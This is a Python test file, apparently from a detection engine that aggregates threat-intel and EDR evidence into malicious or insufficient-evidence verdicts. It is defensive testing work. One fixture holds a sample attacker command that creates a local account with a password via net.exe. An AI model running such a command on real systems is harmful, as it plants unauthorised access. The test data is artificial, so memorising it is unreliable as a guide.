    ux = next(i.indicator_id for i in _live(a2) if i.group_id == "G:x")
    cand = a2.m.v2_rejected_candidate
    assert cand.constituents == [ux, "RF6:OBS:198.51.100.78"]
    pd = next(p for p in cand.pairs if (p.a, p.b) == (ux, "RF6:OBS:198.51.100.77"))
    assert pd.status == "unresolved" and pd.evidence["url"] == AU_URL and pd.evidence["proxy_record"] == "c:px"


def test_f3_every_unresolved_v1_v2_pair_is_reported_and_material_without_m():
    """F3: V1/V2 unresolved pairs (U_pb x U_q and U_q x RF1 of pb, both evaluated by the V2 pass) are exactly the pairs of the
    limitation and of the material blocker (no M); the diagnostic candidate (U_pb + RF6) adds nothing to either."""
    res, c, a = _b3()
    unresolved = sorted((p.a, p.b) for p in a.m.pairs if p.status == "unresolved")
    assert len(unresolved) == 2 and not a.m.established and a.verdict == "insufficient_evidence"
    lim = next(v for v in a.visibility_limitations if v.kind == "independence_unresolved")
    assert lim.detail.startswith(f"pairs {unresolved}:")
    assert _blk(a, f"independence unresolved and material to M: {unresolved}")
    cand = a.m.v2_rejected_candidate
    assert cand.rule == "contributing_plus_rf" and cand.constituents[1] == "RF6:OBS:198.51.100.77"
    assert {(p.a, p.b) for p in cand.pairs if p.status == "unresolved"} <= set(unresolved)


# ---------------------------------------------------------------------------- F4: the S2 exemption and its boundaries
def _bi(kind, pk):
    return BehaviourInstance(bi_id=f"{kind}:{pk}", kind=kind, process_key=pk, observable=f"o:{kind}", root=f"PI:{pk}")


def _ext(kind, *bids):
    return agg.Indicator(indicator_id=f"{kind}:x", kind=kind, tier="S" if kind == "S2" else "U", evidence_provenance="external",
                         root=None, observables=["OBS:198.51.100.77"], record_uids=["c:n"], bi_ids=list(bids))


def test_f4_qualifying_s2_accepts_only_the_au_flow_or_content_hash():
    """F4 / AMB-6: only an S2 on a network_flow or file_hash BI of an AU process is exempt. No other BI kind of the AU (file_write
    alone, process start, registry, access, task/service), no BI of another process, and never TI-U / TI-unverified."""
    kinds_ = ("network_flow", "file_hash", "file_write", "process_start", "registry_set", "process_access", "service_task")
    bis = {b.bi_id: b for b in [_bi(k, "AU") for k in kinds_] + [_bi("network_flow", "OTHER"), _bi("file_hash", "OTHER")]}
    q = lambda i: agg.qualifying_s2(i, bis, {"AU"})                                       # noqa: E731
    assert q(_ext("S2", "network_flow:AU")) and q(_ext("S2", "file_hash:AU"))
    assert q(_ext("S2", "file_write:AU", "file_hash:AU"))                                 # EDR write + hash: via file_hash
    for k in kinds_[2:]:
        assert not q(_ext("S2", f"{k}:AU")), k
    assert not q(_ext("S2", "network_flow:OTHER")) and not q(_ext("S2", "file_hash:OTHER"))
    assert not q(_ext("S2", "file_write:AU", "file_hash:OTHER"))
    for kind in ("TI-U", "TI-unverified"):
        assert not q(_ext(kind, "network_flow:AU")) and not q(_ext(kind, "file_hash:AU"))
    assert agg.S2_EXEMPT_BI_KINDS == ("network_flow", "file_hash")


def _s2_on_au_content():
    """Row 9i (exact approval of the download, the AU) + an EDR content-hash record of the AU's own download + high-tier TI on it."""
    hx = sha("inv.ps1 bytes")
    return run(ROWS["9i"]().events + [edr_file("e", t(6), "{p}", INV, hx), ti("ti", hx, "c:e", **SHA_TI)], P2_LABELS())


def test_f4_external_indicators_carry_only_flow_hash_or_edr_write_bis():
    """F4 schema boundary (PROV/CTX as signed off): a TI unit's BIs are network_flow (ipv4 on a connection/proxy record; the
    transfer flow of a tied sha256), file_hash (the content-hash record) and file_write only from an EDR file record, which then
    also yields a file_hash BI of the SAME process from the same record."""
    cases = [x[1:] for x in _all_frozen_cases()] + [_s2_on_au_content()]
    seen = set()
    for res, c, a in cases:
        bis = {b.bi_id: b for b in res.behaviour_instances}
        for i in (i for i in a.indicators if i.evidence_provenance == "external"):
            kinds_ = {bis[b].kind for b in i.bi_ids}
            seen |= kinds_
            assert kinds_ <= {"network_flow", "file_hash", "file_write"}, (i.indicator_id, kinds_)
            for w in (b for b in i.bi_ids if bis[b].kind == "file_write"):
                twins = [h for h in i.bi_ids if bis[h].kind == "file_hash" and bis[h].process_key == bis[w].process_key
                         and set(bis[h].record_uids) & set(bis[w].record_uids)]
                assert twins, i.indicator_id
                shared = set(bis[twins[0]].record_uids) & set(bis[w].record_uids)
                assert all(record_kind(res.records[u]) == "edr_file" for u in shared)
    assert seen == {"network_flow", "file_hash", "file_write"}


def _au_with_ti(listed, ti_over=None, descendant=False):
    a_ = action(content_sha256_derived=sha(D_AGG_1_SCRIPT), configmgr_script_name=DROP,
                approved_destinations=["198.51.100.77"] if listed else [])
    evs = [change(approved_actions=[a_]), content(text=D_AGG_1_SCRIPT), proc(cmd=enc(D_AGG_1_SCRIPT)),
           net("n", t(2), "{p}", "198.51.100.77"), ti("ti", "198.51.100.77", "c:n", **(ti_over or {}))]
    props = [G_AU()]
    if descendant:
        evs.append(proc("pb", ts=t(10), pid=8800, image=r"C:\Windows\System32\net.exe", parent=PS, ppid=7120,
                        cmd="net.exe user svc_tmp P@ss /add"))
        props.append(G("pb", labels=["local_account_creation"]))
    return run(evs, props)


def test_f4_s2_on_the_au_flow_or_content_reaches_v2_only_through_the_exemption():
    """F4: the S2 is case-3-linked (the V1 pass cannot use it), and without the exemption the V2 pass would exclude it (it sits on
    the AU's case-2 BIs, or shares the record that defeats the AU). Through the exemption it is a V2-pass path -> V2."""
    au = "guid|adm05|{p}"
    for name, (res, c, a) in (("listed flow", _au_with_ti(True)), ("unlisted flow", _au_with_ti(False)),
                              ("content hash", _s2_on_au_content())):
        s2 = a.of_kind("S2")[0]
        case2 = {b for s in c.explanation_scopes if not s.rf7_on_root for b in s.explained_bi_ids}
        defeating = {u for r in a.red_flags if not r.covered and r.root == f"PI:{au}" for u in r.record_uids}
        assert s2.case3_linked_to == [au], name
        assert set(s2.bi_ids) & case2 or set(s2.record_uids) & defeating, name
        bis = {b.bi_id: b for b in res.behaviour_instances}
        assert any(bis[b].process_key == au and bis[b].kind in ("network_flow", "file_hash") for b in s2.bi_ids), name
        assert _paths(a) == [("V2", "unexplained_S", ["S2"], None)] and a.verdict_rule == "V2", name
        assert a.m.v2_rejected_candidate is None, name
    s2 = _s2_on_au_content()[2].of_kind("S2")[0]
    assert s2.known_malicious_content


def test_f4_ti_u_on_the_au_listed_destination_is_never_exempt_in_the_v2_pass():
    """F4 / Q3: corroboration-grade TI-U on the AU's LISTED (case-2) destination + a case-3 descendant U. V1: TI-U alone (the
    descendant is case-3) -> no M. V2 pass (reached: the candidate exists only after it fails): TI-U excluded as AU-derived
    case-2 activity -> the descendant's U stands alone -> V4; the would-be M is diagnostic only. Control: high-tier TI (S2) in
    the same position is exempt -> V2."""
    a = _au_with_ti(True, MED, descendant=True)[2]
    tiu = a.of_kind("TI-U")[0]
    upb = next(i for i in a.of_kind("U") if i.root == "PI:guid|adm05|{pb}")
    assert tiu.case3_linked_to == [] and upb.case3_linked_to and not tiu.explained
    assert not a.m.established and a.verdict == "insufficient_evidence" and a.m.paths == []
    cand = a.m.v2_rejected_candidate
    assert cand.excluded == [f"{tiu.indicator_id}: AU-derived: on the AU's case-2 activity"]
    assert set(cand.constituents) == {tiu.indicator_id, upb.indicator_id}
    a = _au_with_ti(True, None, descendant=True)[2]
    assert a.verdict_rule == "V2" and [p.constituent_kinds for p in a.m.paths] == [["S2"]]
